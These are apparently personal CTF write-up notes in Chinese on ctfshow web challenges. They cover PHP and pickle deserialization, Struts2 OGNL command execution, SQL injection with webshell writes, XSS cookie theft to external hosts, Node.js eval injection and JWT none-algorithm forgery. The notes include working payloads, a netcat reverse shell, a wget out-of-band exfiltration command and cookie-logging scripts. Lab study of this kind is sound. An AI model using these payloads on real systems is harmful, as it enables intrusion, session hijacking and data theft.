当使用 serialize() 函数序列化对象时，\_\_sleep() 方法会被自动调用

\_\_invoke()允许对象像函数一样被调用，增加代码的灵活性

\_\_contruct()构造函数，在对象创建时调用，可以进行一些初始化操作

\_\_destruct()析构函数，在对象销毁时调用，可以进行一些清理操作

\_\_set()设置属性时调用，可以进行一些属性的操作

\_\_get()获取属性时调用，可以进行一些属性的操作

\_\_call()调用不存在的方法时调用，可以进行一些方法的操作

\_\_wakeup()反序列化时调用，可以进行一些反序列化操作

\_\_toString()对象转字符串时调用，可以进行一些字符串的操作

\_\_clone()对象克隆时调用，可以进行一些克隆的操作

## 262

在反序列化之间有替换的时候，可以使用替换来使序列化的长度不变，但是替换后长度发生变化，在这个差值之间逃逸

注意题目中有没有@\*\*\*.php,两个网站之间的cookie公用

## 263

$\_SESSION是保存网站的全局变量的变量,通过session\_start打开。

php和php\_serialize是两种不同的处理器

php处理器输出的session的格式是键名加|加一个不加{}的序列化后的值

php\_serialize处理器输出的session的格式是序列化后的值

ini\_set('session.serialize\_handler','php\_serialize');设置 PHP 会话数据的序列化处理器为 php\_serialize

寻找cookie输入session的地方，寻找可以使用的类方法，记得确认有没有base64编码

注意到index和inc之中的处理器不一样

使用var\_dump(unserialize())来查看能不能反序列化成功

serialize（）函数在序列化后在加几个字会报错，但是并不会影响序列化结果

函数中的\_\_distruct用法并不需要有什么东西来调用他，只需要有unserialize()反序列化出了对象，他就会自动调用\_\_distruct()函数

当储存在session中的序列化被调用的时候会自动全部调用，可以反序列化

## 264

同262，注意序列化的值

## 265

可以通过&地址符将两个变量分配的内存绑定到一个地址上

## 266

file\_get\_contents('php://input')可以获取POST的原始数据，记得用application/x-www-form-urlencoded(raw)进行输入，要使用BP输入

可以通过破坏反序列化的结构但是保留类名的方式来进行判断的绕过

## 267

首先进入网页源码查看是什么框架以及判断一下是什么版本

注意get和post中的变量，可能随着页面变化的变化而变化

命令可以使用外带，通过dnslog.cn来创建网页，然后发送过去，查看结果。

shell\_exec(wget `ls \`.http:\*\*\*\*)将命令发送到服务器，结果外带到网页中

有时候输出不出来可以对shell命令加上|base64来进行编码，然后输出

shell命令可以写webshell

echo "<?php eval($_POST[1]);?>" > 1.php

有时候编码有可能出现问题，需要在shell后面跟一个phpinfo()来输入

shell命令中$ 表示对美元符号 $ 进行转义，使其失去特殊含义，仅作为普通字符 $ 处理。

pwd命令表示显示当前文件夹的路径，可以用来查看当前目录的绝对路径。

## 268

可能存在链子被过滤的情况，这种时候换一个试一试,同一个框架可能存在不同的链子

## 269

换个板子就行

## 270

wow,是全新的链子欸

## 271

是是的框架欸，但是还是直接抄链子，听不懂

## 272

还是框架，输出会被覆盖，可以通过setcookie将结果储存在cookie里面

## 273

同上

## 274

查看网页源代码，发现GET的data传参，然后发现是thinkphp5.1的框架，寻找到相应框架的链子

使用方式是data传参然后lin传shell命令

## 275

直接看源码，序列只要创建就行，并不需要运行什么就可以执行销毁函数，所以直接将命令输入进去

注意shell命令可以通过;来分割

## 276

触发phar反序列化的敏感函数：

文件相关的函数

fileatime / filectime / filemtime

stat / fileinode / fileowner / filegroup / fileperms

file / file\_get\_contents / readfile / fopen

file\_exists / is\_dir / is\_executable / is\_file

is\_link / is\_readable / is\_writeable / is\_writable

parse\_ini\_file

unlink

copy

其他触发函数

image

```
exif_thumbnail

exif_imagetype

imageloadfont

imagecreatefrom***

getimagesize

getimagesizefromstring
```

hash

```
hash_hmac_file

hash_file

hash_update_file

md5_file

sha1_file
```

file / url

```
get_meta_tags

get_headers
```

使用条件竞争进行传入phar的传入和使用同时进行，在读取phar文件的时候会反序列化

通过Phar::getMetadata()获取元数据，PHP 会自动对这些元数据进行反序列化

## 277

python里面序列化和反序列化通过pickle.dumps()和pickle.loads()进行

可以使用反弹shell将已经注入的恶意代码运行，让服务器连接自己的主机，将输入输出重定向到自己

直接反弹bash

nc ATTACK\_IP ATTACK\_PORT -e /bin/bash

# java

<https://github.com/abc123info/Struts2VulsScanTools>

这个部分的题目全是针对struts2的漏洞的，需要下载一个`Struts2Scan`来进行扫描程序的漏洞

通过 `python scan.py -h` 可查看所有参数，以下是最常用的核心参数：

| **参数** | **作用** |
| :--- | :--- |
| `-h`<br/> / `--help` | 查看帮助文档（所有参数说明，必查！） |
| `-u URL` | 扫描单个目标 URL（最常用，如 `http://xxx.com/login.action`<br/>） |
| `-f 文件名` | 批量扫描多个 URL（把目标 URL 逐行写入文本文件，如 `urls.txt`<br/>） |
| `-p 端口` | 指定端口（默认 80/443，若目标端口非默认，如 `8080`<br/>，需手动指定） |
| `-t 线程数` | 设置扫描线程（默认 5，线程越多越快，建议 5-20 之间，避免触发防护） |
| `-timeout 秒数` | 设置请求超时时间（默认 10 秒，网络差时可设为 20，如 `-timeout 20`<br/>） |
| `-proxy 代理` | 通过代理扫描（如 `http://127.0.0.1:8080`<br/>，用于穿透内网或隐藏 IP） |
| `-v` | 详细模式（显示扫描过程、漏洞详情，排错时常用） |

虽然我用不出来，但是先写上

## 279

看路径就知道是S2-001漏洞，是OGNL表达式的

OGNL表达式三个符号%, #, $的含义

%的用途是在标志的属性为字符串类型时，计算OGNL表达式%{}中的值

\#的用途访主要是访问非根对象属性，因为Struts 2中值栈被视为根对象，所以访问其他非根对象时，需要加#前缀才可以调用

$主要是在`Struts 2`配置文件中，引用`OGNL`表达式

S2-001是当用户提交表单数据且验证失败时，服务器使用OGNL表达式解析用户先前提交的参数值，`%{value}`并重新填充相应的表单数据

```javascript
%{#req=@org.apache.struts2.ServletActionContext@getRequest(),#response=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter(),#response.println(#req.getRealPath('/')),#response.flush(),#response.close()}

// @org.apache.struts2.ServletActionContext@getRequest():
// 获取 HttpServletRequest 对象，即当前 HTTP 请求。

// #context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"):
// 获取 HttpServletResponse 对象，用于返回数据给客户端。

// #req.getRealPath('/'):
// 获取 Web 应用的根目录

// #response.println(...):
// 将根目录路径 打印 到 HTTP 响应中

// #response.flush(), #response.close():
// 刷新并关闭响应流，确保数据返回给客户端。
```

根据提示才出来答案是在环境变量中，所以在命令执行查看环境变量

```javascript
%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{"env"})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),#f.getWriter().println(new java.lang.String(#e)),#f.getWriter().flush(),#f.getWriter().close()}
```

```javascript
new java.lang.ProcessBuilder(new java.lang.String[]{“env”})
创建 ProcessBuilder 对象，执行 env 命令, 查看环境变量
redirectErrorStream(true): 让标准错误流和标准输出流合并，避免丢失错误信息。
.start(): 启动进程，执行命令。
读取 env 命令输出
#b = #a.getInputStream(): 获取进程的标准输出流。
#c = new java.io.InputStreamReader(#b): 用 InputStreamReader 读取流内容。
#d = new java.io.BufferedReader(#c): 用 BufferedReader 进行缓存读取，提高效率。
#e = new char[50000]: 分配一个 50,000 字符的缓冲区（存储 env 命令的输出）。
#d.read(#e): 读取命令的输出到 #e 数组中。
返回执行结果
#f = #context.get(“com.opensymphony.xwork2.dispatcher.HttpServletResponse”): 获取 HttpServletResponse。
#f.getWriter().println(new java.lang.String(#e)):
将 env 命令的输出转换为字符串，并通过 HTTP 响应返回给攻击者。
#f.getWriter().flush(), #f.getWriter().close():
确保数据完全写入并关闭响应。
```

也可以使用工具直接扫描，至于怎么找到扫描的文件，看源代码就行了

```javascript



<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN" "http://www.w3.org/TR/html4/loose.dtd">
<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<title>S2-001</title>
</head>
<body>
<center><h2>ctfshow login</h2>
<p><hr> 

			
<form id="login" name="login" onsubmit="return true;" action="/S2-001/login.action" method="post">
<table class="wwFormTable">
	<tr>
    <td class="tdLabel"><label for="login_username" class="label">username:</label></td>
    <td
><input type="text" name="username" value="1" id="login_username"/>
</td>
</tr>

	<tr>
    <td class="tdLabel"><label for="login_password" class="label">password:</label></td>
    <td
><input type="text" name="password" value="1" id="login_password"/>
</td>
</tr>

	<tr>
    <td colspan="2"><div align="right"><input type="submit" id="login_0" value="Submit"/>
</div></td>
</tr>

</table></form>




</body>
</html>
```

其中`action="/S2-001/login.action" method="post"`摆明了告诉我们是扫描这个文件

![1763985332047-0bddf668-cc88-4632-87ab-b29a7b06b1b0.png](1763985332047-0bddf668-cc88-4632-87ab-b29a7b06b1b0-202506.png)

## 280

还是直接扫描这个文件，发现存在漏洞S2-005，直接引用就行了

至于扫描哪一个url还是需要思考的，先看一眼有什么参数可以使用，有没有可以POST传参的东西

`https://bdcb23f5-18ea-40d7-9839-1000e78688f3.challenge.ctf.show/S2-005/example/HelloWorld.action?request_locale=en`这个url中有一个GET参数，直接加上

依旧是工具扫描出结果

## 281

依旧是扫描

看见一个网页抓包一下，发现是POST穿三个参数上去，直接吧三个参数填进去就解决了

![1763987058696-f439e43f-a07b-47b2-b6bc-ad4f5f15a5a2.png](1763987058696-f439e43f-a07b-47b2-b6bc-ad4f5f15a5a2-219608.png)

## 282

和上一道题目一样，但是我并不知道发生了什么。。。

因为告诉我是漏洞S2-008，但是我检测和使用的漏洞都是S2-016

# 代码审计

## 301

先下载一下看一下代码

注意技巧，只看php和js两种东西，查看有没有可以注入的点

发现代码中有漏洞，可以sql注入

```javascript
$username=$_POST['userid'];
$userpwd=$_POST['userpwd'];
$sql="select sds_password from sds_user where sds_username='".$username."' order by id limit 1;";
$result=$mysqli->query($sql);
$row=$result->fetch_array(MYSQLI_BOTH);
```

发现这段代码中没有检测传入的字符串，所以可以sql注入

发现可以时间盲注，直接往里面注入就行了

注意一下时间盲注的时间选择，然后就可以了

![1764040298846-d64adcfa-2bea-4e82-96f3-b76900110bc1.png](1764040298846-d64adcfa-2bea-4e82-96f3-b76900110bc1-379314.png)

可以看见演示版本

我盲注的时候出错了，但是还是猜出来了

```javascript
Database: sds
Table: sds_user
[1 entry]
+----+-----------------+--------------+
| id | sds_password    | sds_username |
+----+-----------------+--------------+
| 1  | c\x01Afshowwwww | admin        |
+----+-----------------+--------------+
```

这个是输出的值，但是明显\X01是有误的值，直接猜密码是ctfshow

## 302

方法同上，更改的地方可以护士不见

但是还有另一种方法：

```javascript
userid=a' union select "<?php phpinfo();?>" into outfile "/var/www/html/a.php" #&userpwd=b
```

可以看见这个里面传入了将<?php phpinfo();?>这个东西写进了a.php中，后面的东西注释掉

至于路径是猜的，但是要求这个路径不能是./，因为这个会直接在mysql的目录中运行，会失败

发现不行，里面显示no\_flag

被耍了，急

但是没事，还可以注入后门

```javascript
userid=a' union select "<?php eval($_POST['a']);?>" into outfile "/var/www/html/c.php" #&userpwd=b
```

直接写进去以后蚁剑连接就能找到一个叫flag.php的东西，打开就有flag了

## 303

他是不是看不起我？

![1764050082043-6ba9cc8d-d28f-4ba8-9f8a-3ff1d3802ab7.png](1764050082043-6ba9cc8d-d28f-4ba8-9f8a-3ff1d3802ab7-657532.png)

注册的时候userid注入不进去，因为它限制了长度

跳转一下函数发现判断是否登录进去的函数在fun中间，密码就是admin

```javascript
<?php
function sds_decode($str){
	return md5(md5($str.md5(base64_encode("sds")))."sds");
}
echo sds_decode("admin");
?>
```

看一下注入的函数，发现注入的函数中直接拼接了，没有加任何的信息

<font style="color:rgba(0, 0, 0, 0.85);background-color:rgba(0, 0, 0, 0.06);">123' and updatexml(1,concat(0x7e,database()),0)#</font>

使用上面这个语句直接通过报错信息输出信息

concat是拼接，updatexml是报错，其中<font style="color:rgba(0, 0, 0, 0.85);background-color:rgba(0, 0, 0, 0.06);">0x7e</font>是~符号，就是用database()将数据库名称输出出来

```javascript
insert into sds_dpt set sds_name='123' and updatexml(1,concat(0x7e,database()),0)#',sds_address ='1',sds_build_date='2025-10-29',sds_have_safe_card='1',sds_safe_card_num='1',sds_telephone='1';XPATH syntax error: '~sds'
```

输出了错误信息，可以看到数据库名称是sds

然后新增一个错误信息输出`123' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)#`

就是检索这个数据库下面的表名

通过表名发现有一个表名叫sds\_fl9g，基本确定这个就是flag

然后就直接获取flag了<code><font style="color:rgb(0, 0, 0);">123' and updatexml(1,concat(0x7e,substr((select * from sds_fl9g),31,60),0x7e),1)#</font></code>

<font style="color:rgb(0, 0, 0);">因为错误输出的长度是有限的，所以需要用substr剪切一下。</font>

## <font style="color:rgb(0, 0, 0);">304</font>

<font style="color:rgb(0, 0, 0);">和上一道题目没有区别</font>

<font style="color:rgb(0, 0, 0);">305</font>

<font style="color:rgb(0, 0, 0);">可以发现反序列化代码</font>

<font style="color:rgb(0, 0, 0);">是从cookie中获取序列化代码</font>

```javascript
class user{
	public $username;
	public $password;
	public function __construct($u,$p){
		$this->username=$u;
		$this->password=$p;
	}
	public function __destruct(){
		file_put_contents($this->username, $this->password);
	}
}
```

```javascript
$user_cookie = $_COOKIE['user'];
if(isset($user_cookie)){
	$user = unserialize($user_cookie);
}
```

是从cookie中的user里面获取东西，然后可以写入文件

# XXS

## 姿势总结

```bash
使用alert进行测试，一般alert能注入的地方location.href也可以
*** : location.href="https://60.215.128.110:44202/1.php?cookie="+document.cookie
1. scirpt 标签
<script> 标签用于定义客户端脚本，比如 JavaScript。
<script>alert(1);</script>
<script>alert("xss");</script>
2. img 标签
<img> 标签定义 HTML 页面中的图像。
<img src=1 onerror=alert(1);>
<img src=1 onerror=alert("xss");>
3. input 标签
<input> 标签规定了用户可以在其中输入数据的输入字段。
onfocus 事件在对象获得焦点时发生：
<input onfocus=alert(1);>
竞争焦点，从而触发onblur事件：
<input onblur=alert(1) autofocus><input autofocus>
input 标签的 autofocus 属性规定当页面加载时 元素应该自动获得焦点。可以通过autofocus属性自动执行本身的focus事件，这个向量是使焦点自动跳到输入元素上，触发焦点事件，无需用户去触发：
<input onfocus="alert(1);" autofocus>
" οnclick=alert(1)>     这样需要点击一下输入框<br>
" onmouseover=alert(1)>  需要鼠标划过输入框<br>
4. details 标签
<details> 标签通过提供用户开启关闭的交互式控件，规定了用户可见的或者隐藏的需求的补充细节。ontoggle 事件规定了在用户打开或关闭 <details> 元素时触发：
<details ontoggle=alert(1);>
使用details 标签的 open 属性触发ontoggle事件，无需用户去点击即可触发：
<details open ontoggle=alert(1);>
5. svg 标签
<svg> 标签用来在HTML页面中直接嵌入SVG 文件的代码
<svg onload=alert(1);>
6. select 标签
<select> 标签用来创建下拉列表
<select onfocus=alert(1)></select>
通过autofocus属性规定当页面加载时元素应该自动获得焦点，这个向量是使焦点自动跳到输入元素上，触发焦点事件，无需用户去触发：
<select onfocus=alert(1) autofocus>
7. iframe 标签
<iframe> 标签会创建包含另外一个文档的内联框架
<iframe onload=alert(1);></iframe>
8. video 标签
<video> 标签定义视频，比如电影片段或其他视频流
<video><source onerror=alert(1)>
9. audio 标签
<audio> 标签定义声音，比如音乐或其他音频流
<audio src=x  onerror=alert(1);>
10. body 标签
<body> 标签定义文档的主体。
<body onload=alert(1);>

onscroll 事件在元素滚动条在滚动时触发。我们可以利用换行符以及autofocus，当用户滑动滚动条的时候自动触发，无需用户去点击触发：
<body
onscroll=alert(1);><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><input autofocus>
11. textarea 标签
<textarea> 标签定义一个多行的文本输入控件
<textarea onfocus=alert(1); autofocus>
12. keygen 标签
<keygen autofocus onfocus=alert(1)> //仅限火狐
13. marquee 标签
<marquee onstart=alert(1)></marquee> //Chrome不行，火狐和IE都可以
14. isindex 标签
<isindex type=image src=1 onerror=alert(1)>//仅限于IE
```

## 316

打开题目是一个输入框

![1763605897017-79e49eb4-8331-4a7c-8822-5a7de170add3.png](1763605897017-79e49eb4-8331-4a7c-8822-5a7de170add3-198907.png)

输入测试一下能不能html直接写进去

```bash
<script>alert(123)</script>
```

![1763605950090-b7258021-4911-43c2-b09f-633fa08fdb3c.png](1763605950090-b7258021-4911-43c2-b09f-633fa08fdb3c-652477.png)

发现显示123，说明可以使用xxs命令注入

然后就需要搭建一个服务器来进入

我这里使用了腾讯云来搭建服务器

![1763606182844-9ec607fd-6432-4d6b-ad9d-379331ef067e.png](1763606182844-9ec607fd-6432-4d6b-ad9d-379331ef067e-257563.png)

![1763606292147-59ea8416-fb6b-4336-a76c-476b887c3424.png](1763606292147-59ea8416-fb6b-4336-a76c-476b887c3424-341521.png)

使用ssh连接一下

这个时候就需要自己部署一个服务器做一下这个题目了

直接宝塔面板

```bash
wget -O install.sh http://download.bt.cn/install/install-ubuntu_6.0.sh && sudo bash install.sh
```

ok了，后面都是图形化的操作界面

下载打开以后下载推荐的配置，下载完成以后新建网站，域名就填外网ip

剩下的随意，之后再新建的网站中建立一个web\*\*\*.php就行了

把脚本到服务器中就行了

```bash
<?php
$cookie = $_GET['cookie'] ?? '无Cookie数据';
$time = date('Y-m-d H:i:s', time());
$logContent = $time . ' | 客户端IP: ' . $_SERVER['REMOTE_ADDR'] . ' | Cookie: ' . $cookie . "\n";
file_put_contents('cookie.txt', $logContent, FILE_APPEND);
echo '数据已接收（在宝塔文件管理中查看 cookie.txt）';
?>
```

这个脚本的目的就是将cookie中的内容加入到cookie.txt这个文件中，类似于日志

在url参数里面就可以利用下面的获取cookie，这段脚本会立即把浏览器重定向到指定地址，并且会将cookie通过url参数传递。

相当于js脚本运行了这个网站，本地网站在运行，所以可以直接获取这个网站的cookie，而在php文件中写了记录当前的cookie

然后将下面这行代码输入进去就行了

```bash
<script>location.href="http://47.96.170.150:360/web316.php?cookie="+document.cookie</script>
```

![1763623817241-0fe849d1-0d96-4f2f-84ff-227bdc00996b.png](1763623817241-0fe849d1-0d96-4f2f-84ff-227bdc00996b-489004.png)

可以在服务器中看见这个

## 317

被禁用了，但是还有其他的可以使用，比如说<img >

```bash
<img src=x οnerrοr=alert(1)>
```

## 318
<img> 被禁用了，但是body还能用

```bash
<body onload=***>
```

做到这道题目的时候我的宝塔面板崩掉了，ssh也崩掉了，不知道为什么，但是服务器还是可以访问，而且文件还在

cookie.txt中的内容太多了，需要手动清理一下，使用rm命令删除文件就行了

还有一些姿势

```bash
<div onclick=***>
<iframe οnlοad=***>
<input onfocus=***>
<a href="#" onclick=***>
```

## 319
还可以使用iframe标签

这个鬼服务器用久了就不能继续用了，不知道为什么

发现重启以后其实静态的数据还是在的

## 320
新增过滤空格,JavaScript支持注释，可以用注释来断开空格位置，这题试试svg标签（用于在网页中嵌入矢量图形）

<svg/**/οnlοad=alert(1);>

## 321-326
同上，我甚至不知道过滤什么

## 327
![1763803895469-7ec382a3-20a1-47c9-95b8-87517d1be057.png](1763803895469-7ec382a3-20a1-47c9-95b8-87517d1be057-241227.png)

收件人必须是admin，不然会出错

这个样子就会将数据储存起来

但是在数据储存的时候会运行程序

## 328
![1763804142058-aca4ae26-5d3a-423f-bf74-b812fe5dc035.png](1763804142058-aca4ae26-5d3a-423f-bf74-b812fe5dc035-426457.png)

显示这样一个界面，但是数据应该是直接进sql，所以并不能找出什么东西，只能管理员看到所有的数据

发现还有一个注册面板，可以从注册面板登进去

登陆进去以后可以获取admin的cookie，通过这个cookie到用户登录界面重新登陆一下试一试

![1763805663562-bf5860eb-e515-4828-98b1-060d4fab0da5.png](1763805663562-bf5860eb-e515-4828-98b1-060d4fab0da5-093906.png)

我尝试的第一次没有成功，第二次成功了，不知道为什么两次的地址不一样

## 329
说是和上面一道题目一样，但是我的cookie一直成功不了

所以索性直接写一段js代码找一下flag

```bash
<script>
$('.laytable-cell-1-0-1').each(function(index,value){
	if(value.innerText.indexOf('ctfshow{')>-1)
	{location.href='http://101.32.9.7/cookie.php?cookie='+value.innerText}
});
</script>

````

这个代码的意思是直接检索所有的表格的单元格的内的所有内容，直接筛选出含还有ctfshow{的字段然后直接输出出来

## 330
这一道题目和之前的都不一样，因为admin的cookie是随时都在改变的，但是有一个更改密码的功能

修改密码是要求你的cookie和账号的cookie是一样的，但是我们根本不知道admin的cookie

我们不知道但是网站自己知道啊

所以直接让admin自己更改密码，直接登陆进去

```bash
<script>location.href="http://127.0.0.1/api/change.php?p=123456";</script>
````

然后直接用户登录，admin，123456就行

![1763826989762-adadf6d4-d4bb-4dfa-bcc2-ed18c9912c45.png](1763826989762-adadf6d4-d4bb-4dfa-bcc2-ed18c9912c45-620814.png)

这道题目因为cookie是随时在变化的，所以不能通过cookie进行任何交换

题目中ctfshow和admin是同一个账号，通过让程序自己进行更改的形式使用正确的cookie更改密码

## 331

过程同上，区别就在更改了POST的传输方式

```bash
<script>$.ajax({url:'http://127.0.0.1/api/change.php',type:'post',data:{p:'123'}})</script>
```

行了，直接通过

## 332

发现有转账方式，说明需要转账，先确定一下思路

确保cookie是对的的情况下使转账金额达到9999元，所以可以直接找一个可以注入的位置，直接使用相应的JS代码写一个转账

![1763829246617-9db7d293-a36a-41ea-847a-281300291327.png](1763829246617-9db7d293-a36a-41ea-847a-281300291327-471301.png)

这个就是转账的包，可以根据这个转账写一个payload

```bash
<script>$.ajax({url:'http://127.0.0.1/api/amount.php',type:'post',data:{u:'q',a:'9999'}})</script>
```

之后直接购买就行了，如果不行就是靶场的问题，重新开一下靶场就行了

如果显示先登录就需要重新开靶场

## 333

同上

# node\_js

## 334

注意关注一下源代码就能发现

```bash
module.exports = {
  items: [
    {username: 'CTFSHOW', password: '123456'}
  ]
};
```

```bash
var findUser = function(name, password){
  return users.find(function(item){
    return name!=='CTFSHOW' && item.username === name.toUpperCase() && item.password === password;
  });
};
```

这两段代码告诉我们ctfshow几个字符非全大写的用户名和密码就能通过

## 335

题目提示了

![1763898961516-5c4960cb-d4ec-4e77-b8bf-02a869ebb82f.png](1763898961516-5c4960cb-d4ec-4e77-b8bf-02a869ebb82f-373379.png)

提示是eval，可以通过eval注入一些东西

```bash
?eval=var a=require('child_process');a.execSync('ls');
```

说明了其中的eval被作为代码执行了，而其中<font style="color:rgb(0, 0, 0);background-color:rgba(0, 0, 0, 0.06);">var a=require('child\_process')</font>是创建子程序运行进程

<font style="color:rgb(0, 0, 0);background-color:rgba(0, 0, 0, 0.06);">a.execSync('ls')</font>是js的shell命令执行函数

## 336

添加了对于两个指令的过滤，但是发现其实可以通过拼接实现

```bash
?eval=var a=require('chil'+'d_pro'+'cess');a['ex'+'ecSync']('ls')
```

其中\[]的方式是拼接函数的名称

注意要把+进行url编译，不然会被识别成空格

## 337

给了一串代码

```javascript
// 1. 引入 Express 框架
var express = require('express');

// 2. 创建路由实例
var router = express.Router();

// 3. 引入 Node.js 内置 crypto 模块（提供加密、哈希计算功能）
var crypto = require('crypto');

// 4. 自定义 MD5 哈希计算函数：接收字符串 s，返回其 16 进制格式的 MD5 结果
function md5(s) {
  return crypto.createHash('md5')  // 创建 MD5 哈希计算实例
    .update(s)                     // 传入待计算的字符串（默认 utf-8 编码）
    .digest('hex');                // 输出 16 进制字符串格式的 MD5 结果（不加 'hex' 则返回 Buffer 二进制）
}

/* GET home page. */  // 注释：该路由处理 GET 方法的根路径（/）请求（首页请求）
// 5. 定义 GET 路由：匹配根路径 /，回调函数处理请求（req=请求对象，res=响应对象，next=下一个中间件）
router.get('/', function(req, res, next) {
  // 6. 设置响应的 Content-Type 为 text/html（告诉客户端返回的是 HTML 格式数据）
  res.type('html');

  // 7. 定义 flag 变量（CTF 题目要保护的目标密钥，实际环境中是真实值，此处用 xxxxxxx 占位）
  var flag='xxxxxxx';

  // 8. 从 GET 参数中获取 a 的值：req.query 是 Express 内置的 GET 参数解析对象
  // 示例：访问 ?a=123 时，req.query.a = '123'；无 a 参数则为 undefined
  var a = req.query.a;

  // 9. 从 GET 参数中获取 b 的值（与 a 参数逻辑一致）
  var b = req.query.b;

  // 10. 核心条件判断（需同时满足 5 个条件才返回 flag，CTF 解题关键）
  if(
    a && b &&                  // 条件1：a 和 b 必须存在（非 undefined、null、空字符串等 falsy 值）
    a.length===b.length &&     // 条件2：a 和 b 的字符串长度必须相等
    a!==b &&                   // 条件3：a 和 b 的字符串内容必须不同
    md5(a+flag)===md5(b+flag)  // 条件4：a+flag 与 b+flag 拼接后的字符串，MD5 哈希值必须相同（MD5 碰撞核心）
  ){
    res.end(flag);  // 11. 满足所有条件：直接返回 flag 给客户端（响应结束）
  }else{
    // 12. 不满足条件：渲染 index 模板页面，传递 msg 变量（值为 'tql'，即“太强了”拼音缩写，纯提示用）
    // 需配合模板引擎（如 EJS、Pug），模板中可通过 <%= msg %> 显示该提示
    res.render('index',{ msg: 'tql'});
  }

});

// 13. 导出路由实例，供主程序（如 app.js）引入并挂载使用
module.exports = router;
```

简而言之就是长度一样，加上flag的md5一样就行了

可以直接用php特性里面的数组卡掉

# JWT

JWT 全称 JSON Web Token。使用 JSON 作为数据载体，通过对称/非对称方式加密方式对数据进行加密并加签，可以安全传输数据保证不被数据篡改。

JWT由头部(Header)、有效载荷(Payload)、签名(Signature)三部分组成，它们之间用点分隔然后每部分数据采用 base64url编码。

头部(Header)包含alg(签名算法)和typ(令牌类型)示例如下：

```bash
{
"alg": "HS256",
"typ": "JWT"
}
```

有效载荷(Payload)包含一些实际需要传输的数据，在这里JWT 规定了以下7个官方字段，供选用

**iss (issuer)：签发人**

**exp (expiration time)：过期时间**

**sub (subject)：主题**

**aud (audience)：受众**

**nbf (Not Before)：生效时间**

**iat (Issued At)：签发时间**

**jti (JWT ID)：编号**

除了官方字段以外，还可以在这个部分定义私有字段，Payload部分示例如下:

```bash
{
  "sub": "1234567890",
  "name": "John Doe",
  "iat": 1516239022
}
```

签名(Signature)这个部分是对头部(Header)和有效载荷(Payload)两部分进行签名，防止数据被篡改。要产生这个部分需要有经过base64url编码的头部，和经过base64url编码的有效载荷，同时服务器还要有一个密钥。然后用头部中指定的加密算法，例如下面的HMACSHA256算法

```bash
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  your-256-bit-secret
)
```

产生签名。签名出来之后把头部，有效载荷，签名三个部分用点分隔拼成一个字符串。完成之后就是完整的jwt。

## 345

打开靶场，发现源代码有提示

![1763515289759-3ae3324b-e56f-47b5-b011-b01bfa5ec75a.png](1763515289759-3ae3324b-e56f-47b5-b011-b01bfa5ec75a-386521.png)

提示我们用admin，直接抓包看一下

![1763515217726-99779ad4-dff9-4b2e-acec-50d50b1803dd.png](1763515217726-99779ad4-dff9-4b2e-acec-50d50b1803dd-216973.png)

其中cookie解码看一下

`{"alg":"None","typ":"jwt"}.[{"iss":"admin","iat":1763515033,"exp":1763522233,"nbf":1763515033,"sub":"user","jti":"6d3d1a94e3c31fdef0b3c6e522b68acd"}]`

发现这个是一个json文件的格式，将sub改成admin再次传入试一下

发现还是不行， 再看一下提示发现是传入/admin/这个目录下的文件才能通过

<font style="color:rgb(77, 77, 77);">这里只需要注意访问的是/admin/而不是/admin因为访问/admin表示访问admin.php而访问/admin/表示访问的是admin目录下默认的index.php</font>

![1763515615906-f9cf76da-1f00-473d-8062-a74ff4fae834.png](1763515615906-f9cf76da-1f00-473d-8062-a74ff4fae834-963106.png)

![1763515638464-5018c31f-2696-447c-96fd-71e47306b843.png](1763515638464-5018c31f-2696-447c-96fd-71e47306b843-572272.png)

再次尝试，通过

*不知道为什么有两个index.php*

## 346

提示同上

抓包看一下

![1763515863571-2d500779-969e-4893-84f5-c86d90ee90db.png](1763515863571-2d500779-969e-4893-84f5-c86d90ee90db-805033.png)

看起来和上一道题目一样

但是看上去解码失败了，jti不完整

![1763516167101-1f1d869a-6cae-4d26-be8c-b8e0eca2d92b.png](1763516167101-1f1d869a-6cae-4d26-be8c-b8e0eca2d92b-554042.png)

发现解压出来的东西是一样的

写一个python代码生成jwt

```bash
import jwt

payload = {
  "iss": "admin",
  "iat": 1763515781,
  "exp": 1763522981,
  "nbf": 1763515781,
  "sub": "admin",
  "jti": "de539d371780581a0b40c663da427a2a"
}

headers = {
  "alg": "none",
  "typ": "JWT"
}

json_web_token = jwt.encode(payload=payload, key="", algorithm="none", headers=headers)
print(json_web_token)

```

输出结果是eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJhZG1pbiIsImlhdCI6MTc2MzUxNTc4MSwiZXhwIjoxNzYzNTIyOTgxLCJuYmYiOjE3NjM1MTU3ODEsInN1YiI6ImFkbWluIiwianRpIjoiZGU1MzlkMzcxNzgwNTgxYTBiNDBjNjYzZGE0MjdhMmEifQ.

发现和直接解码出来的区别是有没有了后面一堆的后缀，展示出来是段乱码

![1763516904632-0b0d3162-bd01-4973-b80b-9e19dfbc68b7.png](1763516904632-0b0d3162-bd01-4973-b80b-9e19dfbc68b7-021982.png)

是这个部分

如果不加这些直接base64编码就能通过

注意后面要加一个.号

ctfshow{bb05be61-2464-4991-af34-d2c1d798a9de}

## 347

看起来都差不多

但是后面有一段签名，要求我们找出这一段签名是什么

使用jwt\_tool工具枚举签名是什么

```bash
python jwt_tool.py [JWT令牌/目标URL] [参数]
```

| `-C -d 字典路径` | 字典模式破解密钥（每行一个候选密钥） | `python jwt_tool.py [JWT] -C -d "C:\weak_keys.txt"` |
| :--- | :--- | :--- |
| `-C -b 长度范围` | 暴力枚举破解（指定密钥长度，如 4-8 位） | `python jwt_tool.py [JWT] -C -b 4-8` |
| `-C -w` | 使用工具内置弱密钥字典破解 | `python jwt_tool.py [JWT] -C -w` |
| `-C -d 字典 -t 线程数` | | |

枚举出来密码是123456

